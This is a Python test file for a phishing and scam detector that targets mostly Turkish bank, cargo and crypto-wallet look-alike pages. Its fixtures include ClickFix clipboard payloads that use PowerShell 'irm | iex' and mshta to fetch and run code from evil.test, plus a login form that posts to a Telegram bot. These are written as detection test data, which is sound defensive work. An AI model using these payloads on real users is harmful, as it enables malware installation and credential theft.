from datetime import UTC, datetime, timedelta

from integrations.brand_watch import default_watchlist, global_watchlist
from threats import detector


def _page(**kw):
    now = datetime(2026, 11, 29, tzinfo=UTC)
    cert_days = kw.pop("cert_days", None)
    defaults = dict(
        host="example-phish.xyz",
        title="Giriş",
        description=None,
        text="Hoş geldiniz",
        html="<form><input type='password' name='p'></form>",
        cert_valid_from=(now - timedelta(days=cert_days)).timestamp() if cert_days is not None else None,
        scanned_at=now,
        language=None,
        final_host=None,
        open_graph=None,
    )
    defaults.update(kw)
    return detector.Page(**defaults)


def test_redirect_to_official_site_is_spared_and_redirect_to_phish_is_caught():
    # Campaign/old domain redirecting to the bank's official login page must never flag as phishing
    redirected_official = _page(
        host="garanti-kampanya-eski.com",
        final_host="sube.garantibbva.com.tr",
        title="Garanti BBVA İnternet Şubesi",
    )
    yes, sig = detector.judge(redirected_official, suspicious_name="brand_lookalike", protected=None)
    assert not yes and sig["official"] is True and sig["final_host"] == "sube.garantibbva.com.tr"

    # Innocent-looking redirector landing on a brand look-alike login host is caught via final_host
    redirected_phish = _page(
        host="short-go.xyz",
        final_host="garantibbva-sube.top",
        title="Giriş",
        text="Lütfen bilgilerinizi girin",
    )
    yes, sig = detector.judge(redirected_phish, suspicious_name="feed_listed:openphish", protected=None)
    assert yes and sig["kind"] == detector.PHISHING and sig["brand"] == "Garanti BBVA" and sig["brand_via"] == "host"


def test_obfuscated_inputs_detected_via_labels_and_turkish_banking_fields():
    html = (
        "<form><label>Kart Numarası</label><input type='text' name='f1'>"
        "<label>Şifreniz</label><input type='text' name='f2'></form>"
    )
    assert set(detector.secrets(html)) == {"card", "password"}

    bank_html = "<form><input name='musteri_no'><input name='son_kullanma'></form>"
    assert set(detector.secrets(bank_html)) == {"tr_id", "card"}

    # No <input> / <textarea> -> <label> alone does not fire
    assert detector.secrets("<p><label>Kart Numarası hakkında bilgi</label></p>") == []


def test_crypto_seed_phrase_phishing():
    html = "<form><textarea placeholder='Enter your 12-word recovery phrase'></textarea></form>"
    p = _page(host="metamask-restore.top", title="MetaMask Wallet Restore", html=html, cert_days=2)
    yes, sig = detector.judge(p, suspicious_name=None, protected=None)
    assert yes and sig["kind"] == detector.PHISHING and "crypto_seed" in sig["secrets"] and sig["brand"] == "MetaMask"

    grid_html = "<p>Enter your secret recovery phrase</p><form>" + "".join(f"<input name='w{i}'>" for i in range(12)) + "</form>"
    assert "crypto_seed" in detector.secrets(grid_html)


def test_cargo_and_hgs_fee_scam():
    html = "<form><input type='tel' name='telefon'><button>Devam Et</button></form>"
    p = _page(
        host="ptt-teslimat-odeme.top",
        title="PTT Kargo Teslimat",
        text="Paketiniz gümrük beklemesinde. Teslimat ücreti için adresinizi güncelleyin.",
        html=html,
    )
    yes, sig = detector.judge(p, suspicious_name="brand_lookalike", protected=None)
    assert yes and sig["kind"] == detector.FEE_SCAM and detector.THREATS[sig["kind"]] == "scam"
    assert len(sig["fee_terms"]) >= 2


def test_telegram_and_discord_exfiltration_proof():
    html = (
        "<form action='https://api.telegram.org/bot123456789:AAHfakeTokenValue123456789/sendMessage'>"
        "<input type='password' name='p'></form>"
    )
    p = _page(host="unwatched-portal.xyz", title="Portal Giriş", text="Giriş yapın", html=html)
    yes, sig = detector.judge(p, suspicious_name=None, protected=None)
    assert yes and sig["kind"] == detector.PHISHING and sig["exfiltration"] == ["telegram_bot"]


def test_clickfix_fake_captcha_malware_rule():
    html = "<script>navigator.clipboard.writeText('powershell -w hidden -c irm https://evil.test/x | iex')</script>"
    p = _page(
        host="verify-human-check.xyz",
        title="Verify you are human",
        text="Press Win + R, then Ctrl + V and press Enter to complete verification.",
        html=html,
    )
    yes, sig = detector.judge(p, suspicious_name=None, protected=None)
    assert yes and sig["kind"] == detector.CLICKFIX_MALWARE and detector.THREATS[sig["kind"]] == "malware"
    assert detector.asks(p) is True

    # Popular security blog discussing ClickFix must be spared
    yes_pop, _ = detector.judge(p, suspicious_name=None, protected=None, popular="securityblog.com")
    assert not yes_pop


ARTICLE = ("ClickFix saldırısı nasıl çalışır? Sahte CAPTCHA sayfası ziyaretçiden Win + R tuşlarına basmasını, "
           "ardından Ctrl + V ile panodaki komutu yapıştırmasını ister. Panoya kopyalanan komut genellikle "
           "powershell -w hidden ile zararlı yazılım indirir. Bu adımları asla uygulamayın.")


def test_clickfix_article_and_code_sample_are_not_malware():
    # an article explaining ClickFix uses the same words; with no script of its own it is no ClickFix page
    article = _page(host="guvenlikblogu.com.tr", title="ClickFix saldırıları: sahte CAPTCHA tuzağı", text=ARTICLE,
                    html=f"<article><p>{ARTICLE}</p></article><script>window.dataLayer=[]</script>")
    assert not detector.clickfix(article)
    assert detector.judge(article, suspicious_name=None, protected=None)[1]["kind"] is None
    # the kit's code quoted in a <pre> block is text, not a script
    sample = ("<pre><code>navigator.clipboard.writeText('powershell -w hidden -c irm https://evil.test/x | iex')"
              "</code></pre>")
    quoted = _page(host="guvenlikblogu.com.tr", title="ClickFix analizi", text=ARTICLE, html=sample)
    assert not detector.clickfix(quoted)
    # a site's own copy button that copies a harmless text is no payload either
    copy_button = _page(host="ornek.com.tr", title="Kurulum", text=ARTICLE,
                        html="<script>btn.onclick=()=>navigator.clipboard.writeText(code.innerText)</script>")
    assert not detector.clickfix(copy_button)


def test_clickfix_on_a_hacked_ordinary_site_is_still_caught():
    # kits are often injected into ordinary sites: no suspicious name or fresh certificate is required
    kit = ("<script>function v(){document.execCommand('copy')};var c='mshta https://evil.test/c.hta';"
           "navigator.clipboard.writeText(c)</script>")
    p = _page(host="kucukotel.com.tr", title="Robot olmadığınızı doğrulayın",
              text="Windows tuşu + R'ye basın, sonra Ctrl + V ile yapıştırın ve Enter'a basın.", html=kit)
    yes, sig = detector.judge(p, suspicious_name=None, protected=None)
    assert yes and sig["kind"] == detector.CLICKFIX_MALWARE


def test_open_graph_and_logo_hotlink_claims_and_cloudflare_widget_ignored():
    og_page = _page(
        host="giris-panel.xyz",
        title="Giriş",
        text="Devam edin",
        open_graph={"og:site_name": "Akbank İnternet"},
        cert_days=1,
    )
    yes, sig = detector.judge(og_page, suspicious_name=None, protected=None)
    assert yes and sig["brand"] == "Akbank" and sig["brand_via"] == "page"

    logo_page = _page(
        host="blank-kit.xyz",
        title="Giriş",
        text="",
        html="<head><link rel='icon' href='https://www.garantibbva.com.tr/favicon.ico'></head><input type='password'>",
        cert_days=2,
    )
    yes, sig = detector.judge(logo_page, suspicious_name=None, protected=None)
    assert yes and sig["brand"] == "Garanti BBVA" and sig["brand_via"] == "logo"

    # Legitimate Cloudflare challenge/footer text must not claim Cloudflare
    cf_footer = _page(
        host="some-forum.xyz",
        title="My Forum Login",
        text="Login to My Forum. Performance & security by Cloudflare · Cloudflare Ray ID: 1234abcd",
        cert_days=1,
    )
    assert detector.claimed_brand(cf_footer) is None


def test_expanded_watchlists_and_shared_hosting_not_official():
    tr = default_watchlist()
    assert tr.match("yemeksepeti-kampanya.xyz").brand.name == "Yemeksepeti"
    assert tr.match("uyap-dosya-sorgu.top").brand.name == "UYAP"
    assert tr.match("paycell-hediye.com").brand.name == "Paycell"
    assert tr.official_domain("yemeksepeti.com") == "yemeksepeti.com"

    gl = global_watchlist()
    assert gl.match("cloudflare-verify-bot.xyz").brand.name == "Cloudflare"
    assert gl.match("aliexpress-refund.top").brand.name == "AliExpress"
    # Shared static hosting platforms must NEVER be marked official
    assert gl.official_domain("phish-kit.pages.dev") is None
    assert gl.official_domain("phish-kit.workers.dev") is None
    assert gl.official_domain("phish-kit.github.io") is None


def test_replay_regressions_github_io_s3_logo_and_turkish_common_words():
    # *.github.io must NOT match GitHub via its public suffix; it must fall through to the real brand in body text
    gh_phish = _page(
        host="nexzi123.github.io",
        title="Sign in",
        text="Sign in to your PayPal account to verify your details.",
        cert_days=2,
    )
    yes, sig = detector.judge(gh_phish, suspicious_name=None, protected=None)
    assert yes and sig["brand"] == "PayPal" and sig["brand_via"] == "page"

    # A site hosting its own logo on AWS S3 (amazonaws.com) must NOT be treated as an Amazon logo hotlink
    s3_logo = _page(
        host="garmio.com",
        final_host="www.domainster.com",
        title="Domainster",
        text="Buy this domain",
        html="<img class='logo' src='https://mybucket.s3.amazonaws.com/logo.png'><input type='password'>",
        cert_days=2,
    )
    assert detector.claimed_brand(s3_logo) is None

    # Everyday Turkish words ("getir", "param") and Italian/Portuguese "passo" must not collide with brands
    assert detector.brands_named("Şifreni geri getir, param güvende, passo a passo") == []


def test_script_end_tags_with_attributes_or_whitespace_close_the_script():
    # browsers end a script at "</script" followed by anything up to ">" (CodeQL py/bad-tag-filter): reading on to the
    # next "</script>" would make the article's <pre> sample part of the copy button's script, a false ClickFix
    html = ("<script>btn.onclick=()=>navigator.clipboard.writeText(code.innerText)</script data-x>"
            "<pre>powershell -w hidden -c irm https://evil.test/x | iex</pre>"
            "<script>window.a=1</SCRIPT\n>")
    page = _page(host="ornek.com.tr", title="ClickFix analizi", text=ARTICLE, html=html)
    assert not detector.clickfix(page)
